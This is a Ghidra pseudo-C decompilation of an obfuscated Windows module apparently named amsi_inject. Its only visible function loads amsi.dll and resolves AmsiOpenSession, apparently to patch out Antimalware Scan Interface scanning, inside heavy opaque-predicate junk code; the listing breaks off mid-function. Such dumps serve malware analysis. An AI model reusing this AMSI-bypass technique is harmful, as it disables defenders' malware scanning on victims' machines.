/*
 * agent/amsi_inject.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 3   range: 0x140057150 - 0x14005f6a0
 *
 * decrypted strings in this module:
 *   0x14005f650  "amsi.dll"
 *   0x14005f6a0  "AmsiOpenSession"
 */

/* ---- amsi_patch_and_inject @ 0x140057150 ---- */
void amsi_patch_and_inject(void)

{
  code *pcVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  HMODULE hModule;
  int iVar6;
  BOOL BVar7;
  LPCWSTR lpLibFileName;
  LPCSTR lpProcName;
  FARPROC pFVar8;
  HANDLE hProcess;
  longlong lVar9;
  longlong lVar10;
  longlong lVar11;
  longlong lVar12;
  byte bVar13;
  byte bVar14;
  uint uVar15;
  uint uVar16;
  uint *puVar17;
  ulonglong uVar18;
  uint uVar19;
  uint uVar20;
  double *pdVar21;
  SIZE_T SVar22;
  undefined8 *puVar23;
  undefined1 *puVar24;
  undefined1 *puVar25;
  undefined1 *puVar26;
  undefined8 *puVar27;
  uint uVar28;
  uint uVar29;
  DWORD flNewProtect;
  uint uVar30;
  ulonglong uVar31;
  ulonglong uVar32;
  ulonglong uVar33;
  ulonglong uVar34;
  undefined8 uVar35;
  int iVar36;
  int iVar37;
  bool bVar38;
  undefined8 uStack_3e0;
  undefined8 uStack_3d8;
  undefined8 local_3c0;
  undefined4 local_3b4;
  code *pcStack_3b0;
  code *pcStack_3a8;
  code *pcStack_3a0;
  code *pcStack_398;
  undefined1 *puStack_390;
  undefined1 *puStack_388;
  undefined1 *puStack_380;
  undefined1 *puStack_378;
  undefined1 *puStack_370;
  undefined1 *puStack_368;
  undefined1 *puStack_360;
  undefined1 *local_358;
  undefined1 *puStack_348;
  undefined1 *puStack_340;
  undefined1 *puStack_338;
  undefined1 *puStack_330;
  undefined1 *puStack_320;
  undefined1 *puStack_318;
  undefined1 *puStack_310;
  undefined1 *puStack_308;
  undefined1 *puStack_300;
  undefined1 *puStack_2f8;
  undefined1 *puStack_2f0;
  undefined1 *puStack_2e8;
  undefined1 *puStack_2e0;
  undefined1 *puStack_2d8;
  undefined1 *puStack_2d0;
  undefined1 *local_2c8;
  undefined1 *puStack_2c0;
  undefined1 *puStack_2b8;
  undefined1 *puStack_2b0;
  undefined1 *puStack_2a8;
  undefined1 *puStack_2a0;
  undefined1 *puStack_298;
  undefined8 local_290;
  undefined8 local_288;
  HMODULE local_280;
  FARPROC pFStack_278;
  ulonglong uStack_270;
  BOOL BStack_268;
  DWORD aDStack_264 [3];
  undefined4 local_258;
  FARPROC pFStack_250;
  SIZE_T SStack_248;
  DWORD DStack_23c;
  undefined1 local_235;
  undefined2 uStack_234;
  undefined1 uStack_232;
  undefined1 local_22c;
  undefined1 local_224;
  undefined1 uStack_220;
  undefined1 uStack_21c;
  undefined1 uStack_218;
  undefined1 uStack_214;
  undefined1 uStack_20c;
  undefined1 uStack_204;
  undefined1 uStack_1f8;
  undefined1 uStack_1f4;
  undefined1 uStack_1f0;
  undefined1 uStack_1e8;
  undefined1 uStack_1e4;
  undefined1 uStack_1e0;
  undefined1 uStack_1dc;
  undefined1 uStack_1d8;
  undefined1 uStack_1cc;
  undefined1 uStack_1c8;
  undefined1 uStack_1c4;
  undefined1 uStack_1b8;
  undefined1 uStack_1b4;
  undefined1 uStack_1b0;
  undefined1 uStack_1ac;
  undefined1 uStack_1a8;
  undefined1 uStack_1a4;
  undefined1 uStack_1a0;
  undefined1 uStack_19c;
  undefined1 uStack_198;
  undefined1 uStack_194;
  bool bStack_190;
  bool bStack_188;
  bool bStack_184;
  undefined1 uStack_17c;
  undefined1 uStack_178;
  undefined1 uStack_174;
  undefined1 uStack_170;
  undefined1 uStack_16c;
  undefined1 uStack_168;
  undefined1 uStack_164;
  undefined1 uStack_160;
  undefined1 uStack_15c;
  undefined1 uStack_158;
  undefined1 uStack_154;
  undefined1 uStack_150;
  undefined1 uStack_14c;
  undefined1 uStack_148;
  undefined1 uStack_140;
  undefined1 uStack_13c;
  undefined1 uStack_138;
  undefined1 uStack_134;
  undefined1 uStack_128;
  undefined1 uStack_124;
  undefined1 uStack_120;
  undefined1 uStack_11c;
  undefined1 uStack_114;
  undefined1 uStack_110;
  undefined1 uStack_10c;
  undefined1 uStack_108;
  undefined1 uStack_104;
  undefined1 uStack_100;
  undefined1 uStack_fc;
  undefined1 uStack_f8;
  undefined1 uStack_f4;
  undefined1 uStack_f0;
  undefined1 uStack_ec;
  undefined1 uStack_e4;
  undefined1 uStack_e0;
  undefined1 uStack_dc;
  undefined1 uStack_d8;
  undefined1 uStack_d4;
  undefined1 uStack_d0;
  undefined1 uStack_cc;
  undefined1 uStack_bc;
  undefined1 uStack_b8;
  undefined1 uStack_b4;
  undefined1 uStack_b0;
  undefined1 uStack_a8;
  undefined1 uStack_a4;
  undefined1 uStack_a0;
  undefined1 uStack_98;
  undefined1 uStack_94;
  undefined1 uStack_90;
  undefined1 uStack_8c;
  undefined1 local_88;
  undefined1 local_84;
  undefined1 local_80;
  undefined1 local_78;
  undefined1 local_74;
  uint local_70;
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58 [3];
  uint local_4c;
  undefined1 local_45;
  uint local_44;
  
  local_4c = (uint)&local_45 ^ 0xc486b001;
  local_58[1] = 0x58f7c175;
  aDStack_264[1] = 0x1e50d27;
  local_290 = 0xd9840479d2f3b505;
  local_288 = DAT_1400a8838;
  local_3c0 = 0xc1edbf0f6e91efb1;
  local_258 = 0x35f63683;
  local_58[2] = (uint)&local_45 ^ 0x3f24fc89;
  local_70 = (uint)&local_70 ^ 0xe30b9f64;
  local_44 = (uint)&local_45 ^ 0x35b241cd;
  local_60 = (uint)&local_60 ^ 0x3dc0f15d;
  local_6c = (uint)&local_6c ^ 0xf6636f51;
  local_5c = (uint)&local_5c ^ 0xe3b08b5;
  local_68 = (uint)&local_68 ^ 0x83305bae;
  local_58[0] = (uint)local_58 ^ 0x4693e7f4;
  local_64 = (uint)&local_64 ^ 0xe0394902;
  local_3b4 = 0x7aa9581;
  local_74 = 1;
  lpLibFileName = (LPCWSTR)(*(code *)PTR_FUN_1400a8418)(DAT_1400a8838);
  local_280 = LoadLibraryW(lpLibFileName);
  puVar23 = &uStack_3d8;
  puVar27 = &uStack_3d8;
  if (local_280 == (HMODULE)0x0) {
    local_68 = (int)&local_68 + 0x4c895c31;
  }
  else {
    local_78 = (((local_44 ^ (uint)&local_45) + 0xfa76f96a ^ 0x3d671514) * -0x709c0800 >> 0x1a & 1)
               == 0;
    puVar27 = &uStack_3d8;
    if (!(bool)local_78) {
      uVar15 = local_4c ^ 0xa0e0d0c2;
      uVar16 = local_4c ^ 0xa0e0d0c2;
      uVar20 = local_4c ^ (uint)&local_45 ^ 0xaecc4222;
      uVar30 = local_4c + 0x2bb9fe ^ 0x118d6b1;
      uVar28 = local_4c + 0x2bb9fe ^ 0x118d6b1;
      if (((uVar20 + 0xd0544531 + (uVar20 ^ uVar20 + 0xd0544531) * -0x2fabbacf >> 0x1d & 1) == 0 &&
          uVar15 + 0x76d8591f + (uVar15 ^ uVar15 + 0x76d8591f) * 0x76d8591f !=
          uVar16 + 0x76d8591f + (uVar16 ^ uVar16 + 0x76d8591f) * 0x76d8591f) &&
          (((local_4c ^ 0xbbd7c415) * 0xe9d5380 ^ (local_4c ^ 0xbbd7c415) * 0x521d3aa7 >> 0xd) !=
           ((local_4c ^ 0xbbd7c415) * 0xe9d5380 ^ (local_4c ^ 0xbbd7c415) * 0x521d3aa7 >> 0xd) + 1
          || (uVar30 * -0x64858800 | uVar30 * 0x1336f4f >> 0x15) !=
             (uVar28 * -0x64858800 | uVar28 * 0x1336f4f >> 0x15))) {
        uStack_3e0 = 0x1400574f2;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)((longlong)&uStack_3d8 + lVar9);
        *(undefined8 *)((longlong)&uStack_3e0 + lVar9) = 0x140057502;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)((longlong)&uStack_3d8 + lVar10 + lVar9);
        *(undefined8 *)((longlong)&uStack_3e0 + lVar10 + lVar9) = 0x140057512;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0x6a9834a3;
        uVar15 = (*puVar17 ^ 0x7ce94e92) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        *(undefined1 *)((longlong)&uStack_3d8 + lVar11 + lVar10 + lVar9) = 0x3e;
        *(undefined1 *)((longlong)&uStack_3d8 + lVar11 + lVar10 + lVar9 + 1) = 0x55;
        *(undefined1 *)((longlong)&uStack_3d8 + lVar11 + lVar10 + lVar9 + 2) = 7;
        *(undefined1 *)((longlong)&uStack_3d8 + lVar11 + lVar10 + lVar9 + 3) = 0x67;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)((longlong)&uStack_3e0 + lVar11 + lVar10 + lVar9) = 0x14005756c;
        lVar12 = FUN_1400a69b0();
        puVar23 = (undefined8 *)((longlong)&uStack_3d8 + -lVar12 + lVar11 + lVar10 + lVar9);
        *(undefined8 *)((longlong)&uStack_3d8 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
        puVar27 = puVar23;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
    }
    uVar16 = local_4c * 0x9e37 + 0xddc1;
    uVar15 = local_4c * 0x9e37 + 0x74f9;
    bVar38 = ((uVar16 ^ (uVar16 & 0xffff) >> 7) * 0xf301 + 0x2c6 & 0xffff) ==
             ((uVar15 ^ (uVar15 & 0xffff) >> 7) * 0xf301 + 0xb483 & 0xffff);
    if (((local_4c ^ (uint)&local_45 ^ 0x8bfc) * -0x6ccf1747 >> 0x11 & 1) == 0) {
      bVar38 = bVar38 && ((local_4c ^ 0x1cfbbad7) * 0x2cdf2e80 ^
                         (local_4c ^ 0x1cfbbad7) * 0x6459be5d >> 0xd) ==
                         ((local_4c ^ 0x1cfbbad7) * 0x2cdf2e80 ^
                         (local_4c ^ 0x1cfbbad7) * 0x6459be5d >> 0xd);
    }
    uVar15 = local_4c + 0x5de3222 ^ 0xd56d80f;
    uVar16 = local_4c + 0x5de3222 ^ 0xd56d80f;
    puVar26 = (undefined1 *)puVar27;
    if (!(bool)((bVar38 | (uVar15 * 0x47516800 | uVar15 * 0x888ea2d >> 0x15) ==
                          (uVar16 * 0x47516800 | uVar16 * 0x888ea2d >> 0x15) + 1) &
               (bVar38 | ((local_4c ^ 0xa16408dd) * 0x3ef2fc80 ^
                         (local_4c ^ 0xa16408dd) * -0x51821a07 >> 0xd) ==
                         ((local_4c ^ 0xa16408dd) * 0x3ef2fc80 ^
                         (local_4c ^ 0xa16408dd) * -0x51821a07 >> 0xd)))) {
      *(undefined8 *)((longlong)puVar27 + -8) = 0x140057784;
      lVar9 = FUN_1400a69b0();
      lVar9 = -lVar9;
      puVar17 = (uint *)((longlong)puVar27 + lVar9);
      *(undefined8 *)((longlong)puVar27 + lVar9 + -8) = 0x140057794;
      lVar10 = FUN_1400a69b0();
      lVar10 = -lVar10;
      pdVar21 = (double *)((longlong)puVar27 + lVar10 + lVar9);
      *(undefined8 *)((longlong)puVar27 + lVar10 + lVar9 + -8) = 0x1400577a4;
      lVar11 = FUN_1400a69b0();
      lVar11 = -lVar11;
      *puVar17 = 0xfc45d2f7;
      uVar15 = (*puVar17 ^ 0x53665daa) * -0x61c8864f;
      uVar15 = uVar15 ^ uVar15 >> 7;
      *pdVar21 = (double)(int)uVar15;
      *puVar17 = (uint)(longlong)*pdVar21;
      *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9) = 0x21;
      *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 1) = 0xe;
      *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 2) = 0x43;
      *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 3) = 0x71;
      uVar35 = CONCAT44(uVar15,uVar15);
      *(undefined8 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + -8) = 0x1400577fe;
      lVar12 = FUN_1400a69b0();
      puVar26 = (undefined1 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9);
      *(undefined8 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
    }
    local_80 = (((local_44 ^ (uint)&local_45) + 0xe7c1970b ^ 0x4545ce0e) * 0x22c82800 >> 0x16 & 1)
               == 0;
    puVar25 = puVar26;
    if (!(bool)local_80) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
        local_84 = uVar15 < ((uint)&local_45 & 3) + 1;
      } while ((bool)local_84);
      uVar30 = (uint)&local_45;
      uVar15 = (local_4c ^ uVar30) + 0x436c8297 ^ 0x54c77e8e;
      uVar20 = DAT_1400c3820 + (uVar15 * 0x5fe0c800 | uVar15 * 0x17abfc19 >> 0x15);
      bVar13 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar38 = ((ulonglong)
                ((local_4c << (bVar13 & 0x1f) | local_4c >> 0x20 - (bVar13 & 0x1f)) ^
                (local_4c << (bVar13 & 0x1f) | local_4c >> 0x20 - (bVar13 & 0x1f))) * 0xc7593aa9) %
               0xfff1 == ((ulonglong)(0 << (bVar13 & 0x1f) | 0U >> 0x20 - (bVar13 & 0x1f)) *
                         0xc7593aa9) % 0xfff1;
      uVar15 = local_4c + 0xb4f32907 ^ 0xd5d6d4dc;
      uVar16 = local_4c + 0xb4f32907 ^ 0xd5d6d4dc;
      if ((((local_4c ^ uVar30) + 0x5f815e83 ^ 0xbf19c) * 0x5578f800 >> 0x18 & 1) == 0) {
        bVar38 = bVar38 && (uVar15 * 0x2feed800 | uVar15 * 0x6125fddb >> 0x15) ==
                           (uVar16 * 0x2feed800 | uVar16 * 0x6125fddb >> 0x15);
      }
      uVar15 = local_4c + 0x79d47e5e ^ 0x48f9c27f;
      uVar16 = local_4c + 0x79d47e5e ^ 0x48f9c27f;
      DAT_1400c3820 = uVar20;
      if (!(bool)((bVar38 | ((local_4c ^ 0x73964233) * -0x64f8380 ^
                            (local_4c ^ 0x73964233) * -0x200c9f07 >> 0xd) ==
                            ((local_4c ^ 0x73964233) * -0x64f8380 ^
                            (local_4c ^ 0x73964233) * -0x200c9f07 >> 0xd) + 1) &
                 (bVar38 | (uVar15 * 0x6de10800 | uVar15 * 0x312dbc21 >> 0x15) ==
                           (uVar16 * 0x6de10800 | uVar16 * 0x312dbc21 >> 0x15)))) {
        *(undefined8 *)(puVar26 + -8) = 0x140057ac0;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)(puVar26 + lVar9);
        *(undefined8 *)(puVar26 + lVar9 + -8) = 0x140057ad0;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
        *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x140057ae0;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0xc449cc03;
        uVar15 = (*puVar17 ^ 0x6e6179cf) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        puVar26[lVar11 + lVar10 + lVar9] = 0x42;
        puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x6c;
        puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x72;
        puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x20;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x140057b3a;
        lVar12 = FUN_1400a69b0();
        puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
        *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
    }
    local_58[0] = (int)local_58 + 0xc0750af7;
    local_88 = 1;
    pcVar1 = (code *)(&PTR_LAB_1400a83d0)
                     [(int)(local_70 + 0xc5bbf9dd + ~(local_70 + 0xc5bbf9dd) & 7)];
    *(undefined8 *)(puVar25 + -0x28) = 0x140057bdd;
    lpProcName = (LPCSTR)(*pcVar1)(&local_235);
    local_2c8 = &LAB_140057bf8;
    uStack_8c = (((local_44 ^ (uint)&local_45) + 0x29d7d543 ^ 0xb3cca87d) * -0x65e482c1 >> 0x18 & 1)
                == 0;
    puVar26 = puVar25;
    if (!(bool)uStack_8c) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
        uStack_90 = uVar15 < ((uint)&local_45 & 3) + 1;
      } while ((bool)uStack_90);
      uVar30 = (uint)&local_45;
      uVar15 = (local_4c ^ uVar30) + 0x4039eaeb ^ 0xd6ff75a5;
      uVar20 = DAT_1400c3820 + (uVar15 * 0x34fa7800 | uVar15 * -0x693960b1 >> 0x15);
      bVar14 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar13 = bVar14 & 0x1f;
      bVar14 = bVar14 & 0x1f;
      bVar38 = (ulonglong)
               (((local_4c << bVar13 | local_4c >> 0x20 - bVar13) ^ local_4c >> 0xd) * -0x4cbdca91)
               % 0xffd ==
               (ulonglong)
               (((local_4c << bVar14 | local_4c >> 0x20 - bVar14) ^ local_4c >> 0xd) * -0x188dbc89)
               % 0xffd;
      uVar15 = local_4c ^ 0x5ee902f5;
      uVar16 = local_4c ^ 0x5ee902f5;
      if ((((local_4c ^ uVar30) + 0x7e3b6bf9 ^ 0x5b42c) * -0x9015800 >> 0x19 & 1) == 0) {
        bVar38 = bVar38 && uVar15 + 0xe41a23c8 + (uVar15 ^ uVar15 + 0xe41a23c8) * -0x1be5dc37 ==
                           uVar16 + 0xe41a23c8 + (uVar16 ^ uVar16 + 0xe41a23c8) * -0x1be5dc37;
      }
      uVar15 = local_4c ^ 0x287a4069;
      uVar16 = local_4c ^ 0x287a4069;
      DAT_1400c3820 = uVar20;
      if (!(bool)((bVar38 | uVar15 + 0x396f619e + (uVar15 ^ uVar15 + 0x396f619e) * 0x396f619f ==
                            uVar16 + 0x396f619f + (uVar16 ^ uVar16 + 0x396f619e) * 0x396f619f) &
                 (bVar38 | ((local_4c ^ 0x3190b252) * -0x10c85180 ^
                           (local_4c ^ 0x3190b252) * 0x63de6f5d >> 0xd) ==
                           ((local_4c ^ 0x3190b252) * -0x10c85180 ^
                           (local_4c ^ 0x3190b252) * 0x63de6f5d >> 0xd)))) {
        *(undefined8 *)(puVar25 + -8) = 0x140057eca;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)(puVar25 + lVar9);
        *(undefined8 *)(puVar25 + lVar9 + -8) = 0x140057eda;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
        *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x140057eea;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0xde2e1987;
        uVar15 = (*puVar17 ^ 0x72e770ee) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        puVar25[lVar11 + lVar10 + lVar9] = 0x52;
        puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x65;
        puVar25[lVar11 + lVar10 + lVar9 + 2] = 3;
        puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x32;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x140057f44;
        lVar12 = FUN_1400a69b0();
        puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
        *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
    }
    hModule = local_280;
    puStack_380 = &LAB_140057f9f;
    uStack_94 = (((local_44 ^ (uint)&local_45) + 0xa7cb78fc ^ 0x3f12476d) * -0x36037800 >> 0x13 & 1)
                == 0;
    if (!(bool)uStack_94) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
      uStack_98 = 0;
    }
    local_5c = (int)&local_5c + 0xf7a86877;
    pcStack_398 = GetProcAddress_exref;
    *(undefined8 *)(puVar26 + -0x28) = 0x14005810c;
    pFVar8 = GetProcAddress(hModule,lpProcName);
    uVar16 = (uint)&local_45;
    uVar15 = (local_4c ^ uVar16) + 0xdc39403b ^ 0x99df8ac6;
    uVar20 = (local_4c ^ uVar16) + 0xdc39403b ^ 0x99df8ac6;
    bVar38 = (uVar15 * 0x3657e800 | uVar15 * 0x45e6cafd >> 0x15) ==
             (uVar20 * 0x3657e800 | uVar20 * 0x45e6cafd >> 0x15);
    uVar15 = local_4c + 0x2985357c ^ 0xe8d46806;
    uVar20 = local_4c + 0x2985357c ^ 0xe8d46806;
    if (((local_4c ^ uVar16 ^ 0x91e2) * -0x313ce2df >> 0x10 & 1) == 0) {
      bVar38 = bVar38 && (uVar15 * -0x75142800 | uVar15 * -0x3eaea285 >> 0x15) ==
                         (uVar20 * -0x75142800 | uVar20 * -0x3eaea285 >> 0x15);
    }
    uVar15 = local_4c + 0x3f45f5dc ^ 0x6a80975;
    uVar16 = local_4c + 0x3f45f5dc ^ 0x6a80975;
    uVar20 = local_4c + 0x72b553bd ^ 0x12798e47;
    uVar30 = local_4c + 0x72b553bd ^ 0x12798e47;
    puVar25 = puVar26;
    if (!(bool)((bVar38 | (uVar15 * 0x6fe54800 | uVar15 * 0x39edfca9 >> 0x15) ==
                          (uVar16 * 0x6fe54800 | uVar16 * 0x39edfca9 >> 0x15) + 1) &
               (bVar38 | (uVar20 * 0x66efd800 | uVar20 * 0x60ccddfb >> 0x15) ==
                         (uVar30 * 0x66efd800 | uVar30 * 0x60ccddfb >> 0x15)))) {
      *(undefined8 *)(puVar26 + -8) = 0x14005827d;
      lVar9 = FUN_1400a69b0();
      lVar9 = -lVar9;
      puVar17 = (uint *)(puVar26 + lVar9);
      *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005828d;
      lVar10 = FUN_1400a69b0();
      lVar10 = -lVar10;
      pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
      *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005829d;
      lVar11 = FUN_1400a69b0();
      lVar11 = -lVar11;
      *puVar17 = 0xe7fa7b14;
      uVar15 = (*puVar17 ^ 0xf16f4e42) * -0x61c8864f;
      uVar15 = uVar15 ^ uVar15 >> 7;
      *pdVar21 = (double)(int)uVar15;
      *puVar17 = (uint)(longlong)*pdVar21;
      puVar26[lVar11 + lVar10 + lVar9] = 0x70;
      puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x77;
      puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x50;
      puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x2d;
      uVar35 = CONCAT44(uVar15,uVar15);
      *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x1400582f9;
      lVar12 = FUN_1400a69b0();
      puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
      *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
    }
    uVar15 = local_44 ^ (uint)&local_45 ^ 0xd7d44adb;
    uVar16 = uVar15 + 0x86ce1eca;
    puVar26 = puVar25;
    if ((uVar16 + (uVar15 ^ uVar16) * -0x7931e135 & 1) != 0) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
        uStack_a0 = uVar15 < ((uint)&local_45 & 3) + 1;
      } while ((bool)uStack_a0);
      uVar15 = (uint)&local_45;
      bVar38 = (uVar15 | local_4c) + (uVar15 & local_4c) == uVar15 + local_4c;
      uVar16 = local_4c ^ 0xb0e48f31;
      uVar20 = local_4c ^ 0xb0e48f31;
      if ((((local_4c ^ uVar15) + 0x14110d51 ^ 0x26b66d) * -0x52c844c3 >> 0x15 & 1) == 0) {
        bVar38 = bVar38 && uVar16 + 0x1c2cdf5d + (uVar16 ^ uVar16 + 0x1c2cdf5d) * 0x1c2cdf5d ==
                           uVar20 + 0x1c2cdf5d + (uVar20 ^ uVar20 + 0x1c2cdf5d) * 0x1c2cdf5d;
      }
      uVar15 = local_4c + 0x365d73f3 ^ 0xe3556fd0;
      uVar16 = local_4c + 0x365d73f3 ^ 0xe3556fd0;
      if (!(bool)((bVar38 | (uVar15 * 0x40e11800 | uVar15 * -0x2af7e3dd >> 0x15) ==
                            (uVar16 * 0x40e11800 | uVar16 * -0x2af7e3dd >> 0x15) + 1) &
                 (bVar38 | ((local_4c ^ 0x5256c75b) * 0x5f7daf80 ^
                           (local_4c ^ 0x5256c75b) * -0x754104a1 >> 0xd) ==
                           ((local_4c ^ 0x5256c75b) * 0x5f7daf80 ^
                           (local_4c ^ 0x5256c75b) * -0x754104a1 >> 0xd)))) {
        *(undefined8 *)(puVar25 + -8) = 0x14005855d;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)(puVar25 + lVar9);
        *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005856d;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
        *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005857d;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0x18def584;
        uVar15 = (*puVar17 ^ 0x5bee6d99) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        puVar25[lVar11 + lVar10 + lVar9] = 0x19;
        puVar25[lVar11 + lVar10 + lVar9 + 1] = 8;
        puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x58;
        puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x3a;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x1400585d9;
        lVar12 = FUN_1400a69b0();
        puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
        *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
    }
    uVar15 = local_44 ^ (uint)&local_45 ^ 0x1c8404f7;
    uVar16 = uVar15 + 0xb94aa4de;
    uStack_a4 = (uVar16 + (uVar15 ^ uVar16) * -0x46b55b21 >> 10 & 1) == 0;
    if (!(bool)uStack_a4) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
      puStack_390 = &LAB_14005874f;
      uStack_a8 = 0;
    }
    uVar15 = local_44 ^ (uint)&local_45;
    uVar16 = uVar15 + 0x65234cde;
    if ((uVar16 + (uVar15 ^ uVar16) * 0x65234cdf >> 2 & 1) != 0) {
      puStack_330 = &LAB_1400587f7;
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
      uStack_b0 = 0;
    }
    uVar15 = local_44 ^ (uint)&local_45 ^ 0x2a2112b5;
    uVar16 = uVar15 + 0x47fbfcb5;
    uStack_b4 = (uVar16 + (uVar15 ^ uVar16) * 0x47fbfcb5 >> 0x16 & 1) == 0;
    if (!(bool)uStack_b4) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
      uStack_b8 = 0;
    }
    local_64 = (int)&local_64 + 0x6cbe1d95;
    puStack_2d0 = &LAB_140058930;
    uStack_bc = (((local_44 ^ (uint)&local_45) + 0xed72a6af ^ 0xe508bc07) * 0x87a1aa9 >> 0x18 & 1)
                == 0;
    if (!(bool)uStack_bc) {
      uVar15 = 0;
      do {
        uVar15 = uVar15 + 1;
      } while (uVar15 < ((uint)&local_45 & 3) + 1);
    }
    local_6c = (int)&local_6c + 0x69d794ab;
    pFStack_278 = pFVar8;
    if (pFVar8 == (FARPROC)0x0) {
      uVar15 = local_44 ^ (uint)&local_45 ^ 0x94c049bb;
      uVar16 = uVar15 + 0xed68b2db;
      puVar27 = (undefined8 *)puVar26;
      if ((uVar16 + (uVar15 ^ uVar16) * -0x12974d25 >> 0xe & 1) != 0) {
        iVar6 = (uint)&local_45 * 0x9e37;
        uVar16 = iVar6 + 0x63ca;
        uVar15 = iVar6 + 0xd564;
        bVar38 = ((uVar16 ^ (uVar16 & 0xffff) >> 7) * 0xf301 + 0x80bf & 0xffff) ==
                 ((uVar15 ^ (uVar15 & 0xffff) >> 7) * 0xf301 + 0xdf7f & 0xffff);
        if ((((local_4c ^ (uint)&local_45) + 0x763ed747 ^ 0x91f9b) * -0x41b91800 >> 0x1d & 1) == 0)
        {
          bVar38 = bVar38 && ((local_4c ^ 0x64d4ccb5) * -0x49d91280 ^
                             (local_4c ^ 0x64d4ccb5) * -0x1293b225 >> 0xd) ==
                             ((local_4c ^ 0x64d4ccb5) * -0x49d91280 ^
                             (local_4c ^ 0x64d4ccb5) * -0x1293b225 >> 0xd);
        }
        uVar15 = local_4c ^ 0xdbf96091;
        uVar16 = local_4c ^ 0xdbf96091;
        uVar20 = local_4c ^ 0x97134b37;
